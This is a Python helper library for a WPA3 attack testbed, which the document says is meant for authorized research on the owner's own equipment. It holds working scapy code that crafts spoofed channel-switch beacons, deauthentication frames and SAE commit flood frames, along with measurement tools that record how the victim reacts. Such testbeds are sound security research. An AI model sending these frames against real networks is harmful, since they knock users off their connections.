#!/usr/bin/env python3
"""
lib_testbed.py — Shared helpers for the WPA3 attack testbed.

Provides: interface control (monitor/managed), victim link/MFP introspection,
real-beacon sniffing + CSA injection, frame crafting (deauth / SAE commit),
and ground-truth measurement (nl80211 event watcher + ping monitor).

The victim is assumed to run on the SAME host (e.g. the internal Intel card),
so its disconnect/reconnect/channel-switch events are read locally via
`iw event` — no third device required.

For authorized security research on your own equipment only.
"""

import os
import re
import subprocess
import threading
import time
from datetime import datetime

try:
    from scapy.all import (
        RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth, Dot11Auth,
        Raw, sendp, sniff,
    )
except ImportError:
    raise SystemExit("Scapy is required: sudo apt install python3-scapy")


# --------------------------------------------------------------------------- #
# Shell helpers
# --------------------------------------------------------------------------- #
def run(cmd, check=False):
    """Run a shell command, return (rc, stdout, stderr)."""
    p = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if check and p.returncode != 0:
        raise RuntimeError(f"cmd failed: {cmd}\n{p.stderr}")
    return p.returncode, p.stdout, p.stderr


def require_root():
    if os.geteuid() != 0:
        raise SystemExit("[!] This must be run as root (sudo).")


# --------------------------------------------------------------------------- #
# Interface control
# --------------------------------------------------------------------------- #
def set_monitor(dev, channel=None, width=None):
    """Put `dev` into monitor mode and optionally set channel."""
    run(f"ip link set {dev} down")
    run(f"iw dev {dev} set type monitor")
    run(f"ip link set {dev} up")
    if channel:
        set_channel(dev, channel, width)


def set_managed(dev):
    run(f"ip link set {dev} down")
    run(f"iw dev {dev} set type managed")
    run(f"ip link set {dev} up")


def set_channel(dev, channel, width=None):
    """Set channel; width e.g. 'HT20', '80MHz' (optional)."""
    cmd = f"iw dev {dev} set channel {channel}"
    if width:
        cmd += f" {width}"
    rc, _, err = run(cmd)
    if rc != 0:
        # some drivers need 'set freq'; ignore here, caller can check
        print(f"[!] set_channel warning: {err.strip()}")
    return rc == 0


# --------------------------------------------------------------------------- #
# Victim introspection
# --------------------------------------------------------------------------- #
def get_link(vic):
    """Return dict describing the victim's current association (or {})."""
    rc, out, _ = run(f"iw dev {vic} link")
    if "Not connected" in out or rc != 0:
        return {}
    d = {"connected": True}
    m = re.search(r"Connected to ([0-9a-f:]{17})", out, re.I)
    if m:
        d["bssid"] = m.group(1).lower()
    m = re.search(r"SSID:\s*(.+)", out)
    if m:
        d["ssid"] = m.group(1).strip()
    m = re.search(r"freq:\s*(\d+)", out)
    if m:
        d["freq"] = int(m.group(1))
        d["channel"] = freq_to_channel(d["freq"])
    m = re.search(r"signal:\s*(-?\d+)", out)
    if m:
        d["signal"] = int(m.group(1))
    return d


def get_pmf(vic):
    """Best-effort MFP/PMF status. Returns '1','2', or 'unknown'.
    WPA3-SAE mandates MFP, so a WPA3 association implies PMF active."""
    for sock in ("/var/run/wpa_supplicant", "/run/wpa_supplicant"):
        rc, out, _ = run(f"wpa_cli -p {sock} -i {vic} status 2>/dev/null")
        if not out:
            continue
        # MFP-active proof comes first: SAE mandates MFP, and a populated
        # mgmt_group_cipher (BIP-*) only appears when MFP is negotiated.
        m = re.search(r"key_mgmt=(\S+)", out)
        if m and "SAE" in m.group(1):
            return "2"  # SAE => MFP required
        if re.search(r"mgmt_group_cipher=BIP", out):
            return "2"  # broadcast mgmt protection active => MFP on
        m = re.search(r"^pmf=(\d)", out, re.M)
        if m:
            return m.group(1)
    return "unknown"


def freq_to_channel(freq):
    if freq == 2484:
        return 14
    if 2412 <= freq <= 2472:
        return (freq - 2412) // 5 + 1
    if 5000 <= freq <= 5900:
        return (freq - 5000) // 5
    if 5955 <= freq <= 7115:
        return (freq - 5950) // 5  # 6 GHz approx
    return 0


def default_gateway(dev):
    rc, out, _ = run(f"ip route show dev {dev} default")
    m = re.search(r"default via ([0-9.]+)", out)
    return m.group(1) if m else None


# --------------------------------------------------------------------------- #
# Beacon sniff + CSA crafting
# --------------------------------------------------------------------------- #
def sniff_beacon(iface, bssid, timeout=5):
    """Capture one beacon from `bssid` on the current channel of `iface`."""
    bssid = bssid.lower()

    def is_target(p):
        return (p.haslayer(Dot11Beacon)
                and p.addr2 is not None
                and p.addr2.lower() == bssid)

    pkts = sniff(iface=iface, lfilter=is_target, count=1, timeout=timeout)
    return pkts[0] if pkts else None


def csa_element(target_channel, mode=1, count=2):
    """Channel Switch Announcement IE (ID 37): mode, new chan, count."""
    return Dot11Elt(ID=37, info=bytes([mode, target_channel, count]))


def secondary_offset_element(offset=0):
    """Secondary Channel Offset IE (ID 62) — helps some 5 GHz clients."""
    return Dot11Elt(ID=62, info=bytes([offset]))


def build_csa_from_beacon(beacon, target_channel, mode=1, count=2):
    """Clone a real beacon and append a CSA element (most reliable)."""
    csa = csa_element(target_channel, mode, count)
    # Rebuild: RadioTap + (Dot11/Beacon/all original elts) + CSA + offset
    frame = RadioTap() / beacon.getlayer(Dot11).copy()
    frame = frame / csa / secondary_offset_element(0)
    return frame


def craft_csa_beacon(bssid, ssid, current_channel, target_channel,
                     mode=1, count=2):
    """Fallback: craft a minimal beacon with CSA from scratch."""
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                  addr2=bssid, addr3=bssid)
    beacon = Dot11Beacon(cap="ESS+privacy")
    ssid_elt = Dot11Elt(ID=0, info=ssid.encode())
    rates_elt = Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24")
    ds_elt = Dot11Elt(ID=3, info=bytes([current_channel]))
    return (RadioTap() / dot11 / beacon / ssid_elt / rates_elt / ds_elt
            / csa_element(target_channel, mode, count))


# --------------------------------------------------------------------------- #
# Other attack frames
# --------------------------------------------------------------------------- #
def craft_deauth(ap_bssid, client_mac, reason=7):
    dot11 = Dot11(type=0, subtype=12, addr1=client_mac,
                  addr2=ap_bssid, addr3=ap_bssid)
    return RadioTap() / dot11 / Dot11Deauth(reason=reason)


def random_mac():
    b = os.urandom(6)
    return "%02x:%02x:%02x:%02x:%02x:%02x" % (
        (b[0] & 0xfe), b[1], b[2], b[3], b[4], b[5])


def craft_noise_frame(length=98):
    """RF-congestion CONTROL frame for N1: a QoS-data frame with random addresses
    and a NON-AP BSSID (addr3), padded to the SAE-commit footprint (~98 B body).
    It occupies the channel at the same rate/size as the SAE flood but is addressed
    to nobody -- our AP filters it on BSSID and never RX-processes it. If this
    reproduces the persistent DoS, the effect is mere channel contention; if not,
    the persistence is specific to SAE commits reaching the AP's state machine."""
    dot11 = Dot11(type=2, subtype=0, addr1=random_mac(),
                  addr2=random_mac(), addr3=random_mac())
    return RadioTap() / dot11 / Raw(load=os.urandom(max(0, length)))


def craft_sae_commit(bssid, src_mac, group_id=19, token=b""):
    """SAE Commit (Auth algo=3, seq=1). group(2)+scalar(32)+element(64).
    `token` optionally prepends a reflected anti-clogging token."""
    import struct
    dot11 = Dot11(type=0, subtype=11, addr1=bssid, addr2=src_mac, addr3=bssid)
    auth = Dot11Auth(algo=3, seqnum=1, status=0)
    body = struct.pack("<H", group_id) + token + os.urandom(32) + os.urandom(64)
    return RadioTap() / dot11 / auth / body


# --------------------------------------------------------------------------- #
# Ground-truth measurement
# --------------------------------------------------------------------------- #
class EventWatcher:
    """Reads `iw event -t` and records events for a given interface."""

    # 'switch'/'ch switch' REMOVED: on iw >=6.x a STA obeying a spoofed CSA prints
    # 'channel switch [started]' (NL80211_CMD_CH_SWITCH_NOTIFY) -- that is the client
    # OBEYING the announcement, not a disassociation. The bare substring 'switch'
    # matched it and made every CSA reaction look like a disconnect (false 100%).
    # TRUE eviction tokens. 'deauth' subsumes 'deauthenticating'/'deauthenticated';
    # 'disassoc' subsumes the longer disassociation tokens. STA-side (disconnected/
    # deauth/disassoc) + the AP/hostapd mirror (del station) are unioned on purpose;
    # _is_true_disc() drops MFP-dropped ('unprot...') lines so a kernel REJECTION of a
    # spoofed frame is never counted as an eviction.
    KEYS_DISC = ("disconnected", "deauth", "disassoc", "del station")
    KEYS_CHSWITCH = ("channel switch",)   # CSA obeyed -> reaction, NOT a disconnect
    KEYS_BEACONLOSS = ("beacon loss",)    # intermediate: CSA moved client off-channel
    KEYS_CONN = ("connected to", "associated", "new station")

    REASON_RE = re.compile(r"reason:?\s*(\d+)", re.I)  # 'reason: 4' and 'reason 7'

    def __init__(self, vic):
        self.vic = vic
        self.events = []           # list of (ts, raw)
        self._proc = None
        self._thr = None
        self._stop = False

    def _reader(self):
        self._proc = subprocess.Popen(
            ["iw", "event", "-t"], stdout=subprocess.PIPE,
            stderr=subprocess.DEVNULL, text=True, bufsize=1)
        for line in self._proc.stdout:
            if self._stop:
                break
            if self.vic in line:
                m = re.match(r"^(\d+\.\d+):", line)
                ts = float(m.group(1)) if m else time.time()
                self.events.append((ts, line.strip()))

    def start(self):
        self._thr = threading.Thread(target=self._reader, daemon=True)
        self._thr.start()

    def stop(self):
        self._stop = True
        if self._proc:
            self._proc.terminate()

    def first_after(self, t0, keys):
        for ts, raw in self.events:
            if ts >= t0 and any(k in raw.lower() for k in keys):
                return ts, raw
        return None

    def _is_true_disc(self, raw):
        """A real eviction: matches KEYS_DISC but is NOT an MFP-dropped frame.
        Under WPA3-SAE the kernel REJECTS a spoofed frame -- the client stays
        associated, so it must never be counted as a disconnect (it would
        mis-attribute claim (b)/(c)). iw 6.7 emits this in two forms: the human
        'unprotected deauth ... discarded' AND the underscored/hyphenated
        'unprot_deauthenticate'/'unprot-disassociate' -- match the common 'unprot'
        prefix so BOTH are dropped (the bare-'unprotected' guard missed the latter)."""
        r = raw.lower()
        return any(k in r for k in self.KEYS_DISC) and "unprot" not in r

    def disconnect_after(self, t0):
        for ts, raw in self.events:
            if ts >= t0 and self._is_true_disc(raw):
                return ts, raw
        return None

    def connect_after(self, t0):
        return self.first_after(t0, self.KEYS_CONN)

    def chswitch_after(self, t0):
        return self.first_after(t0, self.KEYS_CHSWITCH)

    def beaconloss_after(self, t0):
        return self.first_after(t0, self.KEYS_BEACONLOSS)

    def reaction_after(self, t0):
        """Earliest of: CSA obey-event OR a true disconnect -- claim (a)."""
        cands = [x for x in (self.first_after(t0, self.KEYS_CHSWITCH),
                             self.disconnect_after(t0)) if x]
        return min(cands, key=lambda x: x[0]) if cands else None

    def count_disc(self, t0, t1, debounce=1.0):
        """Count TRUE re-eviction cycles in [t0,t1]; debounce groups a
        deauthenticating+deauthenticated pair into one cycle. MFP-dropped
        ('unprotected') frames are excluded -- they are not evictions."""
        last = -1e9
        n = 0
        for ts, raw in self.events:
            if t0 <= ts <= t1 and self._is_true_disc(raw):
                if ts - last > debounce:
                    n += 1
                    last = ts
        return n

    def count_chswitch(self, t0, t1, debounce=1.0):
        """Count CSA obey-reactions in [t0,t1]. A single reaction emits two iw
        lines ~ms apart ('channel switch started' then 'channel switch'); debounce
        groups them so one reaction counts once, not twice."""
        last = -1e9
        n = 0
        for ts, raw in self.events:
            if t0 <= ts <= t1 and "channel switch" in raw.lower():
                if ts - last > debounce:
                    n += 1
                    last = ts
        return n

    def saw_unprotected(self, t0, t1):
        """True if an MFP-dropped frame ('unprot...') was logged in [t0,t1].
        This is positive EVIDENCE that MFP rejected a spoofed deauth/disassoc."""
        return any(t0 <= ts <= t1 and "unprot" in raw.lower()
                   for ts, raw in self.events)

    @staticmethod
    def parse_disc(raw):
        """Extract reason code and origin (by_ap/local) from a disconnect line.
        (No 'unprotected' key: a true-disc line is already MFP-protected -- the
        MFP-dropped signal is window-scoped via saw_unprotected(), so keeping a
        per-line flag here would just be a never-read trap.)"""
        r = raw.lower()
        m = EventWatcher.REASON_RE.search(raw)
        origin = "by_ap" if "(by ap)" in r else ("local" if "(local request)" in r else "")
        return {"reason": int(m.group(1)) if m else None, "origin": origin}


class PingMonitor:
    """Background ping to a target; records up/down with timestamps."""

    def __init__(self, target, interval=0.2, ping_w=1.0):
        self.target = target
        self.interval = interval
        self.ping_w = ping_w       # ping -W timeout: a DOWN probe blocks up to this
        self.samples = []          # (ts, up_bool)
        self._stop = False
        self._thr = None

    def _loop(self):
        while not self._stop:
            up = subprocess.run(
                ["ping", "-c", "1", "-W", str(int(self.ping_w)), self.target],
                capture_output=True).returncode == 0
            self.samples.append((time.time(), up))
            time.sleep(self.interval)

    def start(self):
        self._thr = threading.Thread(target=self._loop, daemon=True)
        self._thr.start()

    def stop(self):
        self._stop = True

    def availability(self, t0=None, t1=None):
        s = [u for ts, u in self.samples
             if (t0 is None or ts >= t0) and (t1 is None or ts <= t1)]
        return 100.0 * sum(s) / len(s) if s else 0.0

    def first_down_after(self, t0):
        for ts, up in self.samples:
            if ts >= t0 and not up:
                return ts
        return None

    def first_up_after(self, t0):
        for ts, up in self.samples:
            if ts >= t0 and up:
                return ts
        return None

    def outage_stats(self, t0, t1):
        """Window-scoped service metrics over [t0,t1], TIME-weighted.

        Critical: _loop runs `ping -c1 -W<w>` synchronously, so an UP probe returns
        in ~0.2s but a DOWN probe BLOCKS up to ~w s on the timeout (~interval+w per
        sample). A plain sample-count fraction therefore UNDER-reports the real
        outage by ~6x (a true 80%-of-window outage would read ~44%). To avoid that
        bias each sample OWNS the wall-time until the next sample (first owns from
        t0, last bounded by t1), CAPPED at one probe quantum (interval+ping_w) so a
        single blocked/stalled probe cannot claim a multi-second outage on its own.

        Returns max_consec_down (the longest run of consecutive DOWN samples) so the
        caller can require a SUSTAINED outage (>=2 samples), not a single blocked
        probe. With <2 samples a duty cycle is undefined -> pct/longest are None."""
        s = sorted((ts, up) for ts, up in self.samples if t0 <= ts <= t1)
        if len(s) < 2:
            return dict(pct_down=None, longest_outage_s=None, n_outages=0,
                        n_samples=len(s), max_consec_down=0)
        span = max(t1 - t0, 1e-9)
        cap = self.interval + self.ping_w   # no single probe represents more than this
        down_time = 0.0
        longest = 0.0
        n_out = 0
        run = 0.0
        consec = max_consec = 0
        for i, (ts, up) in enumerate(s):
            lo = t0 if i == 0 else ts
            nxt = s[i + 1][0] if i + 1 < len(s) else t1
            dt = min(max(nxt - lo, 0.0), cap)
            if not up:
                down_time += dt
                if consec == 0:
                    n_out += 1
                    run = 0.0
                consec += 1
                max_consec = max(max_consec, consec)
                run += dt
                longest = max(longest, run)
            else:
                consec = 0
                run = 0.0
        if down_time > 0:  # an outage that owns wall time lasts >= one quantum
            longest = max(longest, self.interval)
        return dict(pct_down=round(100.0 * down_time / span, 1),
                    longest_outage_s=round(longest, 3),
                    n_outages=n_out, n_samples=len(s), max_consec_down=max_consec)


def now_iso():
    return datetime.now().isoformat()
